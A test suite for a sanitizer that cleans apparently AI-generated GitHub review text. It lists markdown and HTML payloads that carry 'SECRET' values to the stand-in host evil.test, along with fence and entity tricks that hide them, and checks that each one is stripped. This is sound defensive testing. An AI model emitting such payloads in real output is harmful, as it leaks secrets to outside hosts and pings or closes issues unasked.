import { describe, expect, test } from "bun:test";
import { fitReview, renderReview, validateReview } from "../scripts/lib/review";
import { plainLine, sanitize, sanitizeLine } from "../scripts/lib/sanitize";

describe("sanitize", () => {
  test("mentions do not ping anyone", () => {
    expect(sanitize("thanks @octocat and @org/team")).not.toMatch(/@octocat|@org/);
    expect(sanitize("email me at a@b.com")).toContain("a@b.com");
  });

  test("images and foreign links cannot carry data out", () => {
    const out = sanitize("![x](https://evil.test/p?k=SECRET) <img src=https://evil.test/a> [docs](https://evil.test/?d=1) https://evil.test/x");
    expect(out).not.toContain("evil.test");
    expect(out).not.toContain("<img");
  });

  test("multi-line tags, scheme-less URLs, nested links and www autolinks are removed", () => {
    for (const input of [
      '<img\nsrc="//evil.test/?k=SECRET">',
      '<a\nhref="//evil.test/?k=S">click</a>',
      "[![x](a)](//evil.test/?k=SECRET)",
      "see www.evil.test/?k=SECRET",
      "plain //evil.test/x",
    ]) {
      expect(sanitize(input)).not.toContain("evil.test");
      expect(sanitize(input)).not.toMatch(/<(img|a)\b/);
    }
  });

  test("code is left exactly as written, since GitHub renders nothing inside it", () => {
    expect(sanitize("returns `\"\"` for `max <= 0`")).toBe("returns `\"\"` for `max <= 0`");
    const block = "```ts\nif (a < b && c > d) ping(\"@octocat\");\n```";
    expect(sanitize(`Fix:\n${block}`)).toBe(`Fix:\n${block}`);
  });

  test("text outside code is still cleaned next to code", () => {
    const out = sanitize("`a <= b` and <img src=//evil.test/x> @octocat");
    expect(out).toStartWith("`a <= b`");
    expect(out).not.toContain("evil.test");
    expect(out).not.toContain("@octocat");
  });

  test("GitHub links survive", () => {
    expect(sanitize("see https://github.com/a/b/issues/1")).toContain("https://github.com/a/b/issues/1");
  });

  test("a tag line cannot turn the code next to it into live HTML", () => {
    const out = sanitize("<details>\n`<img src=//evil.test/x>`");
    expect(out).not.toMatch(/^<details>/);
  });

  test("a backslash-escaped backtick does not hide a tag", () => {
    expect(sanitize("\\`<img src=//evil.test/x>\\`")).not.toMatch(/<img/);
  });

  test("closing keywords cannot close other issues", () => {
    expect(sanitize("Fixes #12 and closes other/repo#3")).not.toMatch(/Fixes #12|closes other\/repo#3/);
    expect(sanitize("fixes https://github.com/o/r/issues/5")).not.toContain("issues/5");
  });
});

describe("text that only looks like code", () => {
  // A parser that shares nothing with sanitize decides what is code here.
  const live = (text: string) => Bun.markdown.html(text, { autolinks: true }).replace(/<pre>[\s\S]*?<\/pre>|<code[\s\S]*?<\/code>/g, "");
  const attack = "<img src=//evil.test/x> @octocat [l](https://evil.test/a)";
  // Each makes it easy to take the attack for code where GitHub renders it, or the other way round.
  const cases = {
    "a removed link that changes the backticks around it": `\n\`www.e.test\`\`\`\`\`\`x\`\`${attack}\`www.e.test\\\`\`\` (x`,
    "a fence with a backtick after it": `\`\`\` a\`\n\n${attack}\n\n\`\`\``,
    "a fence closed by a longer one": `\`\`\`\nx\n\`\`\`\`\n${attack}\n\`\`\``,
    "a fence closed by an indented one": `\`\`\`\nx\n   \`\`\`\n${attack}\n\`\`\``,
    "a fence opened by an indented one": `   \`\`\`\na\n\`\`\`\n${attack}\n\`\`\``,
    "a fence in a list that ends": `- a\n  \`\`\`\n${attack}\n  \`\`\``,
    "a code span across table cells": `| a | b |\n|---|---|\n| \` | ${attack} | \` |`,
    "a backtick taken by a link": `[a](\`) ${attack} \``,
    "a backtick taken by a URL": `https://github.com/\`${attack}\``,
  };
  for (const [name, text] of Object.entries(cases)) {
    test(`${name} hides nothing, also after the second pass in publish`, () => {
      for (const out of [sanitize(text), sanitize(sanitize(text))]) expect(live(out)).not.toMatch(/<img|evil\.test|@octocat/);
    });
  }

  test("a formula cannot take the backticks of a code span", () => {
    expect(sanitize(`$\`${attack}\`$`)).toBe(`&#36; \`${attack}\` &#36;`);
  });

  test("entities, slashes and underscores do not bring a mention or a closing keyword back", () => {
    for (const text of ["&#64;octocat", "&commat;octocat", "a/@octocat", "_@octocat_"]) expect(sanitize(text)).not.toMatch(/(?<!&amp;)(?:&#64;|&commat;|@)octocat/);
    for (const text of ["_Fixes #12_", "Fixes GH-12"]) expect(sanitize(text)).not.toMatch(/#12|GH-12/);
  });

  test("a link target GitHub would decode into another host is removed", () => {
    for (const text of ["[x](/\\/evil.test/a)", "[x](/&#47;evil.test)", "[x](https://github.com\\@evil.test)", "https://github.com]@evil.test"]) {
      expect(sanitize(text)).toContain("link removed");
    }
  });

  test("cutting long text never opens code, and keeps to the limit", () => {
    const text = `${"word ".repeat(10)}\`${attack} ${"x".repeat(200)}\``;
    for (let max = 60; max < 200; max += 7) {
      const out = sanitize(text, max);
      expect(out.length).toBeLessThanOrEqual(max);
      expect(live(out)).not.toMatch(/<img|@octocat/);
    }
  });

  test("ordinary reviews keep their formatting", () => {
    const text = "Use `Array<string>` and `@types/node`:\n\n```ts\nconst a = b < c && d > e;\n```\n\n- item\n  ```sh\n  bun test\n  ```\n\nSee [docs](https://github.com/a/b) (https://github.com/a/b/issues/1).";
    expect(sanitize(sanitize(text))).toBe(text);
    const table = "| a |\n| - |\n| `x<y>` |\n\n```ts\na < b;\n```";
    expect(sanitize(sanitize(table))).toBe(table);
  });

  test("a list item stays on one line, and a title gets no entities", () => {
    expect(sanitizeLine(`\`\`\`\n${attack}\n\`\`\`\nend`)).not.toContain("\n");
    expect(plainLine("fix: keep\narr[0] in `a < b` for @bob", 100)).toBe("fix: keep arr[0] in `a < b` for @\u200bbob");
  });
});

describe("validateReview", () => {
  const diff = [
    "diff --git a/src/a.ts b/src/a.ts",
    "--- a/src/a.ts",
    "+++ b/src/a.ts",
    "@@ -10,3 +10,4 @@ fn",
    " keep",
    "-old",
    "+new",
    "+added",
    " tail",
  ].join("\n");

  test("inline comments must point at lines in the diff", () => {
    const review = validateReview(
      {
        summary: "Looks fine",
        comments: [
          { path: "src/a.ts", line: 11, body: "check this" },
          { path: "src/a.ts", line: 99, body: "far away" },
          { path: "other.ts", line: 1, body: "not in diff" },
        ],
      },
      diff,
    );
    expect(review.comments).toEqual([{ path: "src/a.ts", line: 11, body: "check this" }]);
    expect(review.findings.join("\n")).toContain("far away");
    expect(review.findings.join("\n")).toContain("not in diff");
  });

  test("a range that starts far outside the diff costs its suggestion, not the review", () => {
    for (const start_line of [-5_000_000_000, -100_000_000, 0]) {
      const [comment] = validateReview({ summary: "x", comments: [{ path: "src/a.ts", line: 11, start_line, body: "b", suggestion: "y" }] }, diff).comments;
      expect(comment).toEqual({ path: "src/a.ts", line: 11, body: "b" });
    }
  });

  test("a review too long for GitHub loses whole parts, the checked list first", () => {
    const long = Array.from({ length: 20 }, (_, i) => `${i} \`${"x".repeat(1000)}\``);
    const review = validateReview({ summary: "Sum.", findings: long, fixed: long, checked: long }, diff);
    const body = fitReview(review, { followUp: true, extras: "" }, 45_000);
    expect(body.length).toBeLessThanOrEqual(45_000);
    expect(body).toContain("Still open or new");
    expect(body).not.toContain("What I checked");
    expect(body).toEndWith("fit GitHub's limit._");
  });

  test("the layout puts the verdict first and folds what was checked", () => {
    const review = validateReview(
      { verdict: "changes", summary: "Adds stats.", findings: ["`median` mutates its input."], checks: "`bun test` failed.", checked: ["Ran the tests"] },
      diff,
    );
    const body = renderReview(review, { followUp: false, extras: "" });
    expect(body.startsWith("**⚠️ Needs changes**\n\nAdds stats.")).toBe(true);
    expect(body).toContain("**Findings**\n- `median` mutates its input.");
    expect(body).toContain("<details><summary>What I checked</summary>");
    expect(validateReview({ summary: "x", verdict: "approve" }, diff).verdict).toBe("comments");
  });
});
